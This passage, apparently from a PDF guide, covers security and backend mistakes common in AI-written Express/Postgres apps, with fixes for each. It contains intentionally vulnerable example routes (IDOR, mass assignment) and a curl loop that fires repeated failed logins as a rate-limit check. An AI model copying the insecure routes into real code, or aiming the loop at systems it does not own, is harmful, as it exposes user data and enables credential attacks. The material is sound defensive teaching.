OPENAI_API_KEY . You ran git add . and pushed to a public repo. Bots
scan public GitHub and grab keys within minutes.

Then the second mistake: "Oops, I'll delete the file and commit again."
The key is still in the git history. Anyone can get it with git log -p .

Fix 1: .gitignore from day one

✅ .gitignore (root)

node_modules/ dist/ .env .env.* !.env.example *.pem \*.key

✅ server/.env.example (this one is committed)

NODE_ENV=development PORT=4000
DATABASE_URL=postgres://user:password@localhost:5432/notenest
JWT_SECRET=change-me-to-48-random-bytes OPENAI_API_KEY=
REDIS_URL=redis://localhost:6379 CORS_ORIGINS=http://localhost:5173

Fix 2: validate config at startup

With a missing secret, the server starts quietly and fails later with
strange errors. Fail at startup instead:

// server/src/config.js import "dotenv/config"; import { z } from "zod";

const Env = z.object({ NODE_ENV: z.enum(\["development", "test",
"production"\]).default("development"), PORT:
z.coerce.number().default(4000), DATABASE_URL: z.string().url(),
JWT_SECRET: z.string().min(32, "JWT_SECRET needs at least 32
characters"), OPENAI_API_KEY: z.string().min(1), CORS_ORIGINS:
z.string().default(""), });

export const config = Env.parse(process.env); // wrong config = the
server won't start

It leaked? Follow this order

1.  Revoke / rotate everything: OpenAI, Stripe, the DB password, the JWT
    secret. Create new ones. This is the first and most important step.

### Source PDF --- page 22

2.  Check the provider's usage and billing, and set alerts.

3.  Changing the JWT secret logs out all old sessions automatically
    (that's good).

4.  To clean the history, use git filter-repo or BFG. But assume the key
    was already copied, so never skip step 1.

Tools that prevent it

Turn on GitHub secret scanning + push protection (repo Settings → Code
security). Pushes with keys get blocked.

    gitleaks as a pre-commit hook: gitleaks protect --staged . Note: gitleaks is a standalone binary, not

an npm package. Install it with brew install gitleaks , scoop install
gitleaks , a release from GitHub, or Docker ( docker run -v
"\$PWD:/repo" zricethezav/gitleaks:latest detect --source /repo ).

Keep production secrets in your hosting platform's environment variables
(Render, Railway, Vercel, AWS). Avoid copying .env files to servers.

Don't print secrets in logs either. Remove console.log(process.env)
after debugging.

🔍 1-minute test: in your repo, run git log --all --oneline -- .env (any
output means .env was committed at some point). gitleaks detect (after
installing it) scans the whole history.

### Source PDF --- page 23

10 · SECURITY No rate limit = easy DDoS

What happens

Without rate limits, one script can send thousands of requests per
second:

Login brute force: try a list of common passwords until one matches. AI
endpoint abuse: call /api/ai/summary in a loop → your OpenAI bill. OTP /
email spam: call signup or "forgot password" in a loop → SMS/email bills
and blacklisting. Server down: hit a heavy-query endpoint over and over
→ the DB at 100% CPU → the app is down for everyone.

Fix: express-rate-limit

npm install express-rate-limit

✅ server/src/middleware/rateLimit.js

import rateLimit from "express-rate-limit";

// A light limit for all API routes export const apiLimiter =
rateLimit({ windowMs: 60 \* 1000, // 1 minute limit: 120, // per IP
standardHeaders: "draft-7", legacyHeaders: false, });

// Login: a strict limit that only counts failed attempts export const
loginLimiter = rateLimit({ windowMs: 15 \* 60 \* 1000, limit: 10,
skipSuccessfulRequests: true, message: { error: "Too many attempts. Try
again in 15 minutes." }, });

// AI: a per-USER limit (changing IPs won't help) export const aiLimiter
= rateLimit({ windowMs: 60 \* 60 \* 1000, limit: 30, keyGenerator: (req)
=\> `user:${req.user.id}`, // use after requireAuth });

export const signupLimiter = rateLimit({ windowMs: 60 \* 60 \* 1000,
limit: 5 });

// app.js app.set("trust proxy", 1); // behind Render/Heroku/Nginx: the
real IP app.use("/api", apiLimiter); app.use(express.json({ limit:
"100kb" })); // don't let a 50 MB body crash the server

trust proxy: behind a load balancer, every request shows the same IP
(the proxy's) → all users share one limit. Set trust proxy correctly.
But don't set it to true without a proxy, or attackers can fake the
X-Forwarded-For header and bypass the limit.

### Source PDF --- page 24

Multiple servers? Use a Redis store

The default limiter keeps counts in memory. 3 server instances = 3
separate counts = 3x the limit. Use a shared store:

import { RedisStore } from "rate-limit-redis"; import { createClient }
from "redis";

const redis = createClient({ url: process.env.REDIS_URL }); await
redis.connect(); // startup waits for Redis: OK for a limiter that
should fail closed

export const apiLimiter = rateLimit({ windowMs: 60 \* 1000, limit: 120,
store: new RedisStore({ sendCommand: (...args) =\>
redis.sendCommand(args) }), });

More layers

Basic rate limiting and bot protection on Cloudflare / your CDN, so
heavy traffic never reaches your server.

For AI, track a daily budget per user in the database (tokens used), not
just the request count.

Always paginate heavy endpoints and use LIMIT (point 14).

🔍 1-minute test: in a terminal: for i in \$(seq 1 30); do curl -s -o
/dev/null -w "%{http_code}" -X POST https://api.app.com/api/auth/login
-H "Content-Type: application/json" -d
'{"email":"a@b.com","password":"x"}'; done . After a few requests you
should see 429.

### Source PDF --- page 25

11 · SECURITY IDOR: other users' data

What happens

IDOR = Insecure Direct Object Reference. The user is logged in (auth
works), but the API never checks whether this note belongs to this user.

A user opens their note: GET /api/notes/41 . They change 41 to 42 in the
URL → someone else's note opens. A script that loops from 1 to 100000 →
the whole database. This is one of the most common bugs in real apps,
and AI misses it almost every time.

❌ The AI's code

router.get("/:id", requireAuth, async (req, res) =\> { // auth is
there... const { rows } = await pool.query("SELECT \* FROM notes WHERE
id = \$1", \[req.params.id\]); res.json(rows\[0\]); // ...but no
ownership check });

router.put("/:id", requireAuth, async (req, res) =\> { await
pool.query("UPDATE notes SET title=\$1, content=\$2 WHERE id=\$3",
\[req.body.title, req.body.content, req.params.id\]); // edits anyone's
note res.json({ ok: true }); });

Fix: an owner condition in every query

✅ server/src/routes/notes.js

router.get("/:id", async (req, res, next) =\> { try { const { rows } =
await pool.query(
`SELECT id, title, content, updated_at FROM notes           WHERE id = $1 AND user_id = $2`,
// ownership \[req.params.id, req.user.id\] ); if (!rows\[0\]) return
res.status(404).json({ error: "Note not found" }); res.json(rows\[0\]);
} catch (err) { next(err); } });

// validate() + schemas come from point 12+ (without them, a missing
field = a 500 error) router.put("/:id", validate(IdParam, "params"),
validate(NoteInput), async (req, res, next) =\> { try { const { rowCount
} = await pool.query(
`UPDATE notes SET title = $1, content = $2, updated_at = now()           WHERE id = $3 AND user_id = $4`,
\[req.body.title, req.body.content, req.params.id, req.user.id\] ); if
(rowCount === 0) return res.status(404).json({ error: "Note not found"
}); res.json({ ok: true }); } catch (err) { next(err); } });

Why 404 and not 403? A 403 tells the attacker that note 42 exists. A 404
reveals nothing.

### Source PDF --- page 26

Mass assignment: IDOR's sibling

// ❌ req.body goes straight into the update: the user can send {
"user_id": 7 } or { "role": "admin" } await updateUser(req.user.id,
req.body);

// ✅ pick only the allowed fields const { name, bio } = req.body; await
pool.query("UPDATE users SET name=\$1, bio=\$2 WHERE id=\$3", \[name,
bio, req.user.id\]);

What if I use UUIDs?

UUIDs ( a3f1... ) are hard to guess, which helps. But a UUID is not a
fix: IDs leak through URLs, logs and shared links. You always need the
ownership check. A UUID is just an extra layer.

An extra wall: Postgres Row-Level Security

ALTER TABLE notes ENABLE ROW LEVEL SECURITY; CREATE POLICY notes_owner
ON notes USING (user_id = current_setting('app.user_id', true)::bigint);
-- 'true' = missing_ok: if the setting is not set, you get 0 rows
instead of an error -- in each request's transaction: SELECT
set_config('app.user_id', \$1, true)

Two traps: (1) RLS does not apply to the table owner or to superusers.
Your app must connect as a separate role that doesn't own the table (or
use ALTER TABLE notes FORCE ROW LEVEL SECURITY ). (2) set_config(...,
true) only lasts for the current transaction, so run it and your queries
inside the same BEGIN ... COMMIT on the same connection.

Supabase is built on this. If RLS is not enabled, the whole table can be
public through the anon key. If you use Supabase, check RLS on every
table.

🔍 1-minute test: create two accounts (A and B). Create a note as A and
copy its ID. Log in as B and try GET , PUT and DELETE /api/notes/\<A's
ID\> . All three should return 404.

### Source PDF --- page 27

12 · SECURITY Outdated and fake npm packages

What happens

90% of your app's code wasn't written by you: it lives in node_modules .
Three risks:

1.  Old packages with known bugs (CVEs): for example old versions of
    jsonwebtoken , express or axios . Attackers target apps using public
    lists of these.

2.  Hallucinated packages ("slopsquatting"): sometimes the AI suggests a
    package that doesn't exist. Attackers register that exact name on
    npm and put malware in it. You run npm install → malware.

3.  Typosquatting: expresss , reqeust , lodahs . One letter off, with
    malware inside that steals your .env .

Fix 1: verify before you install

The AI suggested a new package? Spend 30 seconds before installing:

Search the name on npmjs.com: weekly downloads (thousands? millions?),
last publish date, a GitHub repo link.

New account, 0 downloads, published yesterday = don't install it.

Check the spelling. Copy names from the official docs, not from the AI's
text.

Fix 2: audits + automatic updates

npm audit \# known vulnerabilities npm audit --omit=dev \# production
dependencies only npm audit fix \# safe updates npm outdated \# what is
old

✅ .github/dependabot.yml

version: 2 updates: - package-ecosystem: "npm" directory: "/server"
schedule: { interval: "weekly" } - package-ecosystem: "npm" directory:
"/client" schedule: { interval: "weekly" }

Dependabot opens update PRs every week. Merge them when the tests (point
19) pass.

Fix 3: lockfile + npm ci

Commit package-lock.json . Everyone gets the exact same versions.

    In CI and production, use npm ci , not npm install . It installs exactly what the lockfile says and fails

on mismatches.

Malware often runs through postinstall scripts. For unknown packages in
CI, consider npm ci -- ignore-scripts .

### Source PDF --- page 28

Fewer packages = less risk

Don't add a package for tiny jobs like is-odd or left-pad . Write the 5
lines yourself. Every dependency is a new door.

🔍 1-minute test: run npm audit --omit=dev . Any high/critical issue =
fix it today. Check every name in package.json on npmjs.com: any unknown
or 0-download packages?

### Source PDF --- page 29

12+ · SECURITY BONUS Input validation + security headers

Add these two things next to points 03-12. They stop a lot of mistakes
on their own.

Input validation with zod

The AI often trusts req.body . Is title a string or a 5 MB object? Is
email even an email? Put a schema on every route:

✅ server/src/schemas/note.js

import { z } from "zod";

export const NoteInput = z.object({ title: z.string().trim().min(1,
"Title is required").max(200), content:
z.string().max(20000).default(""), tags:
z.array(z.string().max(30)).max(10).default(\[\]), }).strict(); //
rejects extra fields (user_id, role)

export const IdParam = z.object({ id: z.coerce.number().int().positive()
});

✅ server/src/middleware/validate.js

export const validate = (schema, where = "body") =\> (req, res, next)
=\> { const r = schema.safeParse(req\[where\]); if (!r.success) { return
res.status(400).json({ error: "Invalid input", details:
r.error.flatten().fieldErrors }); } req\[where\] = r.data; // clean,
typed data moves on next(); };

// usage router.post("/", validate(NoteInput), createNote);
router.get("/:id", validate(IdParam, "params"), getNote);

Bonus: use the same zod schema in your React form too (
react-hook-form + @hookform/resolvers/zod ). Users get instant errors,
and the server enforces the same rule. One schema, two places.

Note: in Express 5, req.query is a getter and can't be reassigned. For
query strings, store the result in a separate field like req.validQuery
= r.data .

Security headers with helmet

npm install helmet

import helmet from "helmet"; app.use(helmet()); // one line, many safe
headers app.disable("x-powered-by");

### Source PDF --- page 30

Header What it does

Content-Security-Policy Only scripts from allowed sources run (the
second wall against XSS)

Strict-Transport-Security The browser always uses HTTPS

X-Content-Type-Options: nosniff The browser doesn't guess file types

X-Frame-Options / frame-ancestors Nobody can put your site in an iframe
for clickjacking

Referrer-Policy Full URLs (with tokens) don't leak to other sites

HTTPS everywhere

Always use HTTPS in production. Render, Vercel, Railway and Cloudflare
give it for free. secure: true on cookies only works with HTTPS.

🔍 1-minute test: enter your domain at securityheaders.com: you should
get an A or B. Send bad data to your API ( {"title": 123, "role":
"admin"} ): you should get 400, not 500 and not success.

### Source PDF --- page 31

PART 3 Backend + Scale

It works for 10 users. Why does it fall over at 10,000?

13 Schema planning · 14 N+1 + indexes · 15 Caching · 16 Error handling ·
17 Logs + monitoring · 18 Backups + rollback

### Source PDF --- page 32

13 · BACKEND No database schema planning

What happens

With every prompt, the AI adds a new column to a table. Three months
later: the notes table has tags as a comma-separated string, a
duplicated user_email , no foreign keys and no NOT NULL . The result:

Duplicate users (the same email twice, because there is no UNIQUE)

Orphan rows (a user was deleted, their notes are still there with no
owner)

Strange bugs ( title is NULL, so React crashes)

Every new feature gets harder, because nobody knows the shape of the
data

Fix: 15 minutes on paper first

Before writing code, write down which things (entities) exist and how
they relate.

     users 1 ───── * notes * ───── * tags          (one user has many notes,
       │                 │                           one note has many tags)
       │                 └── * note_shares * ── users   (a note shared with others)
       └── * password_resets

✅ server/src/db/migrations/001_init.sql

CREATE TABLE users ( id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
email text NOT NULL UNIQUE CHECK (email = lower(email)), password_hash
text NOT NULL, role text NOT NULL DEFAULT 'user' CHECK (role IN ('user',
'admin')), created_at timestamptz NOT NULL DEFAULT now() );

CREATE TABLE notes ( id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
user_id bigint NOT NULL REFERENCES users(id) ON DELETE CASCADE, title
text NOT NULL CHECK (length(title) BETWEEN 1 AND 200), content text NOT
NULL DEFAULT '', is_public boolean NOT NULL DEFAULT false, -- used in
point 15 likes integer NOT NULL DEFAULT 0 CHECK (likes \>= 0),
created_at timestamptz NOT NULL DEFAULT now(), updated_at timestamptz
NOT NULL DEFAULT now() );

CREATE TABLE tags ( id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
name text NOT NULL UNIQUE );

CREATE TABLE note_tags ( -- many-to-many, not a comma string note_id
bigint NOT NULL REFERENCES notes(id) ON DELETE CASCADE, tag_id bigint
NOT NULL REFERENCES tags(id) ON DELETE CASCADE, PRIMARY KEY (note_id,
tag_id) );

CREATE TABLE password_resets ( -- used in point 07 id bigint GENERATED
ALWAYS AS IDENTITY PRIMARY KEY, user_id bigint NOT NULL REFERENCES
users(id) ON DELETE CASCADE, token_hash text NOT NULL UNIQUE, expires_at
timestamptz NOT NULL

### Source PDF --- page 33

);

CREATE INDEX notes_user_updated_idx ON notes (user_id, updated_at DESC);

Rules the AI forgets

NOT NULL by default. If a column can't be empty, enforce it at the
database level. Then app bugs can't reach the data.

UNIQUE wherever duplicates are wrong (email, username, slug).

Foreign keys with a deliberate ON DELETE (CASCADE, SET NULL or
RESTRICT).

CHECK constraints for simple rules (role values, length).

    timestamptz (with time zone) and text  (in Postgres, varchar(255) brings no benefit).

Money? Use numeric(12,2) or integer cents. Never float (0.1 + 0.2 ≠
0.3).

Migrations: the schema is code too

The AI often says "run this SQL in pgAdmin". The problem: your
production database and your laptop's database drift apart, and nobody
knows what changed when.

A migration = numbered SQL files that run in order, live in git, and are
the same in every environment.

npm install node-pg-migrate

✅ server/package.json (scripts part)

{ "scripts": { "migrate": "node-pg-migrate -m src/db/migrations up",
"migrate:down": "node-pg-migrate -m src/db/migrations down",
"migrate:new": "node-pg-migrate -m src/db/migrations create" } }

npm run migrate:new -- add-notes-archived \# creates a file; write both
up and down in it

// src/db/migrations/1731000000000_add-notes-archived.js export const up
= (pgm) =\> { pgm.addColumn("notes", { archived: { type: "boolean",
notNull: true, default: false } }); }; export const down = (pgm) =\> {
pgm.dropColumn("notes", "archived"); };

Safe changes on big tables

On a table with 1 million rows, some changes lock the table and the app
stops:

Change Safe way

New column Adding it with a default is fast in Postgres 11+

New index CREATE INDEX CONCURRENTLY (no lock)

### Source PDF --- page 34

Change Safe way

Rename a column New column → write to both → copy the data → drop the
old one (3 deploys)

Add NOT NULL Fill the data first, then CHECK ... NOT VALID , then
validate

🔍 1-minute test: run `\d n`{=tex}otes in psql: how many columns are
nullable that shouldn't be? Are there foreign keys? This query finds
duplicate emails: SELECT lower(email), count(*) FROM users GROUP BY 1
HAVING count(*) \> 1;

### Source PDF --- page 35

14 · BACKEND N+1 queries + missing indexes

What happens: N+1

The notes list needs each note's tags too. The AI's code:

❌ The AI's code

router.get("/", async (req, res) =\> { const { rows: notes } = await
pool.query( "SELECT \* FROM notes WHERE user_id = \$1",
\[req.user.id\]); // 1 query for (const note of notes) { // + N queries
const { rows } = await pool.query(
`SELECT t.name FROM tags t JOIN note_tags nt ON nt.tag_id = t.id           WHERE nt.note_id = $1`,
\[note.id\]); note.tags = rows.map((r) =\> r.name); } res.json(notes);
});

10 notes = 11 queries: 20 ms on your laptop, you won't notice. 500 notes
= 501 queries × 2 ms of network = over 1 second, on every request. 100
users at once = the DB connection pool runs out = everything stops. This
is the N+1 problem (1 list query + N item queries).

Fix: one query with JOIN + aggregate

✅ server/src/routes/notes.js

router.get("/", async (req, res, next) =\> { try { const { rows } =
await pool.query(
`SELECT n.id, n.title, n.updated_at,                  COALESCE(array_agg(t.name ORDER BY t.name) FILTER (WHERE t.name IS NOT NULL), '{}') AS    tags           FROM notes n           LEFT JOIN note_tags nt ON nt.note_id = n.id           LEFT JOIN tags t       ON t.id = nt.tag_id           WHERE n.user_id = $1           GROUP BY n.id           ORDER BY n.updated_at DESC           LIMIT 50`,
\[req.user.id\] ); res.json(rows); } catch (err) { next(err); } });

Another option (when the JOIN gets complex): 2 queries. First get the
notes, then get all their tags at once with WHERE note_id = ANY(\$1) ,
and map them in JS. From N+1 down to 2 queries.

React has N+1 too

// ❌ Each list item fetches on its own = 50 items, 50 API calls
function NoteRow({ id }) { const \[tags, setTags\] = useState(\[\]);
useEffect(() =\> { fetch(`/api/notes/${id}/tags`).then(r =\>
r.json()).then(setTags); }, \[id\]); ...

### Source PDF --- page 36

} // ✅ The list API returns the tags with the data (the query above).
One call.

Pagination: never all rows

SELECT \* FROM notes without LIMIT = one day, 100,000 rows in one
response. Always use LIMIT . For long lists, use keyset (cursor)
pagination. OFFSET 50000 is slow because the DB reads 50,000 rows and
throws them away:

-- page 1 SELECT id, title, updated_at FROM notes WHERE user_id = \$1
ORDER BY updated_at DESC, id DESC LIMIT 20; -- next page: send the last
row's (updated_at, id) SELECT id, title, updated_at FROM notes WHERE
user_id = \$1 AND (updated_at, id) \< (\$2, \$3) ORDER BY updated_at
DESC, id DESC LIMIT 20;

Missing indexes

An index works like the index at the back of a book. Without one, the DB
has to read every row (a Seq Scan). You won't notice with 1,000 rows.
With 1 million, every query takes seconds.

Where do you need an index? On columns that appear often in WHERE , JOIN
and ORDER BY :

-- notes list: WHERE user_id ORDER BY updated_at -- (already created in
001_init.sql in point 13; on an existing big table you would use:) --
CREATE INDEX CONCURRENTLY notes_user_updated_idx ON notes (user_id,
updated_at DESC);

-- Postgres does NOT create indexes on foreign keys automatically CREATE
INDEX CONCURRENTLY note_tags_tag_idx ON note_tags (tag_id);

-- login: WHERE email = \$1 → the UNIQUE constraint already creates an
index

-- a trigram index for title search (ILIKE '%abc%') CREATE EXTENSION IF
NOT EXISTS pg_trgm; CREATE INDEX CONCURRENTLY notes_title_trgm_idx ON
notes USING gin (title gin_trgm_ops);

EXPLAIN ANALYZE: ask the database

EXPLAIN ANALYZE SELECT id, title FROM notes WHERE user_id = 42 ORDER BY
updated_at DESC LIMIT 20;

-- ❌ Without an index: Limit (actual time=180.2..180.3 rows=20) -\>
Sort (Sort Key: updated_at DESC) -\> Seq Scan on notes (rows=1200 ...
Rows Removed by Filter: 998800) Execution Time: 180.5 ms

-- ✅ With the index: Limit (actual time=0.03..0.09 rows=20) -\> Index
Scan using notes_user_updated_idx on notes Execution Time: 0.1 ms

Seq Scan + a huge "Rows Removed by Filter" = you need an index. (These
numbers are examples. Your data will differ.)

### Source PDF --- page 37

CONCURRENTLY can't run inside a transaction. Most migration tools wrap
each migration in a transaction, so the migration fails. In
node-pg-migrate, call pgm.noTransaction() at the top of that migration's
up .

How to find slow queries

-- enable the pg_stat_statements extension, then: SELECT calls,
round(mean_exec_time::numeric, 1) AS avg_ms, left(query, 80) AS query
FROM pg_stat_statements ORDER BY mean_exec_time \* calls DESC LIMIT 10;

This shows which queries take the most total time. Fix those first.

Indexes have a cost too

Every index slows down writes (inserts and updates must update the
index) and uses disk space. Don't index every column. Only index for
queries that really run.

🔍 1-minute test: turn on query logging in the server (or wrap
pool.query and count the calls). Load the notes list page once: how many
queries ran? More than 3 = check for N+1. Run EXPLAIN ANALYZE on each
main query: a Seq Scan on a big table = add an index.

### Source PDF --- page 38

15 · BACKEND No caching layer

What happens

The homepage shows "Trending public notes". The same heavy query runs
for every visitor, even though the data changes once every 5 minutes.
1,000 visitors a minute = 1,000 identical queries. The DB gets tired and
the page gets slow.

A cache = compute once, then serve the same answer for a while.

The cache-aside pattern (the most common one)

     request ──► in Redis? ──yes──► return (1 ms)
                     │ no
                     ▼
               Postgres query (50 ms) ──► store in Redis (TTL 5 min) ──► return

✅ server/src/lib/cache.js

import { createClient } from "redis";

export const redis = createClient({ url: process.env.REDIS_URL,
disableOfflineQueue: true, // when Redis is down, commands fail fast
instead of waiting }); redis.on("error", (e) =\> console.error("redis
error", e.message)); redis.connect().catch(() =\> {}); // don't block
startup; the client keeps retrying in the background

export async function cached(key, ttlSeconds, loader) { if
(redis.isReady) { try { const hit = await redis.get(key); if (hit)
return JSON.parse(hit); } catch { /\* Redis error? Serve from the DB,
don't crash the app \*/ } } const value = await loader(); if
(redis.isReady) { redis.set(key, JSON.stringify(value), { EX: ttlSeconds
}).catch(() =\> {}); } return value; }

A trap the AI often writes: await redis.connect() at the top of the
file. If Redis is down when the server starts, startup hangs forever.
And by default node-redis queues commands while disconnected, so
redis.get() waits instead of failing. That's why this version doesn't
await connect() , turns off the offline queue, and checks isReady .

// usage router.get("/trending", async (req, res, next) =\> { try {
const data = await cached("trending:v1", 300, async () =\> { const {
rows } = await pool.query(
`SELECT id, title, likes FROM notes WHERE is_public             ORDER BY likes DESC LIMIT 20`);
return rows; });

### Source PDF --- page 39

res.json(data); } catch (err) { next(err); } });

Invalidation: the hardest part

When data changes, the old cache is wrong. Two approaches:

TTL: the entry expires on its own after 5 minutes. Simple. If slightly
old data is fine, this is the best choice. Delete on write: a note is
updated → delete its key ( note:`<id>`{=html} ), so the next read loads
fresh data. Use this when you need fresh data.

router.put("/:id", async (req, res, next) =\> { try { // ... UPDATE
query (with ownership) ... if (redis.isReady) await
redis.del(`note:${req.params.id}`).catch(() =\> {}); // next read is
fresh res.json({ ok: true }); } catch (err) { next(err); } });

When you cache user-specific data, put the user ID in the key:
notes:user:42 . If the key is just notes:list by mistake, user A's data
will show up for user B. That is a security bug.

Other caching layers

Layer What When

Browser / React React Query / SWR: no refetching the same data In every
app

HTTP Cache-Control header, ETag Public data that rarely changes

CDN Images, JS, CSS at the edge Static assets: always

Redis Computed results, sessions, rate limits Heavy, frequent reads

// React Query: same key = served from cache, no refetch until staleTime
const { data } = useQuery({ queryKey: \["notes"\], queryFn: () =\>
fetch("/api/notes", { credentials: "include" }).then((r) =\> r.json()),
staleTime: 30_000, });

🔍 1-minute test: think of your most-hit endpoint. Send the same request
10 times and count the DB queries: 10 = no cache. Do your static files'
response headers include Cache-Control ?

### Source PDF --- page 40

16 · BACKEND Zero error handling

What happens

The AI's code has no try/catch , or it has catch (e) { console.log(e) }
and never sends a response. Three results:

1.  The request hangs: the user's spinner keeps spinning.
2.  The server crashes: an unhandled promise rejection → the Node
    process exits → the app is down for every user.
3.  Info leaks: the error stack trace goes to the client: file paths,
    SQL, library versions → a map for attackers.

Fix 1: one global error handler

✅ server/src/lib/errors.js

export class AppError extends Error { constructor(status, message, code
= "APP_ERROR") { super(message); this.status = status; this.code = code;
} } export const notFound = (msg = "Not found") =\> new AppError(404,
msg, "NOT_FOUND"); export const badRequest = (msg) =\> new AppError(400,
msg, "BAD_REQUEST");

✅ server/src/middleware/errorHandler.js

import { AppError } from "../lib/errors.js";

export function errorHandler(err, req, res, next) { // AppError = ours.
Express/body-parser errors carry a 4xx status too // (413 body too
large, 400 bad JSON): keep those instead of turning them into 500. const
status = err instanceof AppError ? err.status :
Number.isInteger(err.status) && err.status \>= 400 && err.status \< 500
? err.status : 500; const safeToShow = err instanceof AppError \|\|
(status \< 500 && err.expose);

     req.log?.error({ err, reqId: req.id }, "request failed");   // details only in logs

     res.status(status).json({
       error: safeToShow ? err.message : "Something went wrong. Please try again later.",
       code: err instanceof AppError ? err.code : status < 500 ? "BAD_REQUEST" : "INTERNAL",
       reqId: req.id,                                             // for support
     });

}

Why the extra 4xx check? Without it, a body over the express.json()
limit (413) or broken JSON (400) becomes a 500. Your monitoring then
fills with fake "server errors" that were really client mistakes.

// app.js: AFTER all routes app.use((req, res) =\>
res.status(404).json({ error: "Route not found" }));
app.use(errorHandler);

### Source PDF --- page 41

Fix 2: get async errors to the handler

Express 4 does not catch a rejected promise from an async function by
itself. Write try/catch + next(err) in every route (as in these notes),
or use a wrapper:

export const ah = (fn) =\> (req, res, next) =\> Promise.resolve(fn(req,
res, next)).catch(next);

router.get("/:id", ah(async (req, res) =\> { const note = await
getNote(req.params.id, req.user.id); if (!note) throw notFound("Note not
found"); res.json(note); }));

In Express 5, async errors reach next(err) automatically. Check your
version: npm ls express .

Fix 3: a process-level safety net

process.on("unhandledRejection", (err) =\> { logger.error({ err },
"unhandledRejection"); }); process.on("uncaughtException", (err) =\> {
logger.fatal({ err }, "uncaughtException"); process.exit(1); // state
may be broken: restart (PM2/Docker/platform) });

Timeouts: avoid hangs

// DB pool export const pool = new pg.Pool({ connectionString:
config.DATABASE_URL, max: 10, connectionTimeoutMillis: 5000,
statement_timeout: 10000, // cancel queries longer than 10 s });

// External APIs (OpenAI etc.) const r = await fetch(url, { ...opts,
signal: AbortSignal.timeout(15000) });

React side: error boundaries + error states

When one component crashes, React turns the whole page white. With an
Error Boundary, only that part shows a fallback:

import { ErrorBoundary } from "react-error-boundary";

function Fallback({ error, resetErrorBoundary }) { return (
```{=html}
<div role="alert" className="error-box">
```
         <p>This section didn't load.</p>
         <button onClick={resetErrorBoundary}>Try again</button>
       </div>
     );

}

`<ErrorBoundary FallbackComponent={Fallback}>`{=html}
`<NotesList />`{=html} `</ErrorBoundary>`{=html}

Handle all 3 states of every fetch: loading, error, data. The AI often
writes only the data part:

### Source PDF --- page 42

const { data, isLoading, error } = useQuery({ queryKey: \["notes"\],
queryFn: fetchNotes }); if (isLoading) return `<Spinner />`{=html}; if
(error) return `<ErrorBox message="Couldn't load your notes" />`{=html};
if (data.length === 0) return
`<Empty text="No notes yet. Create your first one!" />`{=html}; return
`<List notes={data} />`{=html};

And check res.ok in your fetch wrapper. fetch does not throw on 404 or
500:

export async function api(path, opts = {}) { const res = await
fetch(`/api${path}`, { credentials: "include", ...opts, headers: {
"Content-Type": "application/json", ...opts.headers } }); const body =
await res.json().catch(() =\> ({})); if (!res.ok) throw new
Error(body.error ?? `Request failed (${res.status})`); return body; }

🔍 1-minute test: stop the database (or set a wrong DATABASE_URL) and
use the app: did the server crash? Did the client see a stack trace?
Call the API with a wrong ID: you should get a clean 404 JSON. Go
offline in React: a white screen or a proper message?

### Source PDF --- page 43

17 · BACKEND No logs or monitoring

What happens

A user says "the app didn't work last night". What do you have?
console.log("here") and console.log("data", data) . When did it happen,
for which user, which request: no idea. Worst of all, the app was down
and a user told you, not your monitoring.

You need three things: logs (what happened), error tracking (what broke)
and uptime/metrics (is it fine right now).

Fix 1: structured logs with pino

npm install pino pino-http

✅ server/src/lib/logger.js

import pino from "pino";

export const logger = pino({ level: process.env.LOG_LEVEL ?? "info",
redact: \["req.headers.authorization", "req.headers.cookie",
"*.password", "*.token"\], });

// app.js import pinoHttp from "pino-http"; import crypto from "crypto";

app.use(pinoHttp({ logger, genReqId: (req) =\>
req.headers\["x-request-id"\] ?? crypto.randomUUID(), customProps: (req)
=\> ({ userId: req.user?.id }), }));

Every request becomes one JSON line: time, method, URL, status, response
time, request ID. Now you can search: "all 500 errors for userId 42 last
night".

{"level":30,"time":1731000000000,"reqId":"9f1c...","userId":42,"req":
{"method":"GET","url":"/api/notes"},"res":{"statusCode":200},"responseTime":34}

Never put these in logs: passwords, tokens, cookies, full request
bodies, API keys. That is what redact is for. More people can usually
see logs (and logs leak too).

Fix 2: error tracking with Sentry

npm install @sentry/node \# server npm install @sentry/react \# client

// server/src/instrument.js: must load before everything else. // With
ESM ("type": "module"), start the server like this:

### Source PDF --- page 44

// node --import ./src/instrument.js src/server.js import \* as Sentry
from "@sentry/node"; Sentry.init({ dsn: process.env.SENTRY_DSN,
environment: process.env.NODE_ENV, tracesSampleRate: 0.1 });

// app.js: after the routes, before your own errorHandler
Sentry.setupExpressErrorHandler(app);

// client/src/main.jsx import \* as Sentry from "@sentry/react";
Sentry.init({ dsn: import.meta.env.VITE_SENTRY_DSN }); // the DSN is
public, not a secret

Now every crash sends an email/Slack alert with the stack trace,
browser, user and how many times it happened.

Fix 3: health check + uptime

app.get("/health", async (req, res) =\> { try { await pool.query("SELECT
1"); res.json({ status: "ok", uptime: process.uptime() }); } catch {
res.status(503).json({ status: "db_down" }); } });

Have UptimeRobot / Better Stack (free plans) check /health every 1-5
minutes → you get a phone/email alert the moment it goes down.

What to monitor (to start)

    Error rate: what % of requests return 5xx?

Latency: p95 response time (95% of requests are faster than this)

DB: connections, slow queries (point 14)

Cost: a daily alert on your OpenAI/cloud bill

🔍 1-minute test: ask yourself: "If the app goes down right now, how
long until I find out, and how?" If the answer is "a user will tell me",
set up UptimeRobot today. Throw an error on purpose: did it show up in
Sentry?

### Source PDF --- page 45

18 · BACKEND No backups or rollback

What happens

Three scenarios that happen to every team sooner or later:

1.  The AI wrote a migration with DROP COLUMN → it ran on production →
    the data is gone.
2.  Someone ran DELETE FROM notes without a WHERE → everyone's notes are
    gone.
3.  A new deploy broke login → how do you bring back the old version?
    Nobody knows.

No backups doesn't mean "a bad day". It means the end of the business.

Fix 1: automated backups

Use managed Postgres (Neon, Supabase, RDS, Render, Railway). These give
you daily backups + point- in-time recovery (PITR): "give me the
database as it was yesterday at 3:42 PM". Check that it is ON in your
plan and how many days it keeps.

On your own server, use a pg_dump cron job:

#!/bin/bash \# /opt/backup/pg_backup.sh: daily at 2 AM (crontab: 0 2 \*
\* \* /opt/backup/pg_backup.sh) set -euo pipefail
TS=$(date +%Y-%m-%d_%H%M)
   pg_dump "$DATABASE_URL" -Fc -f /tmp/notenest\_$TS.dump
   aws s3 cp /tmp/notenest_$TS.dump s3://notenest-backups/daily/ \# keep
it OFF the server rm /tmp/notenest\_\$TS.dump \# S3 lifecycle rule:
delete after 30 days

Fix 2: test a restore (the most important step)

A backup you have never restored is not a backup. It is a hope. Restore
one every month.

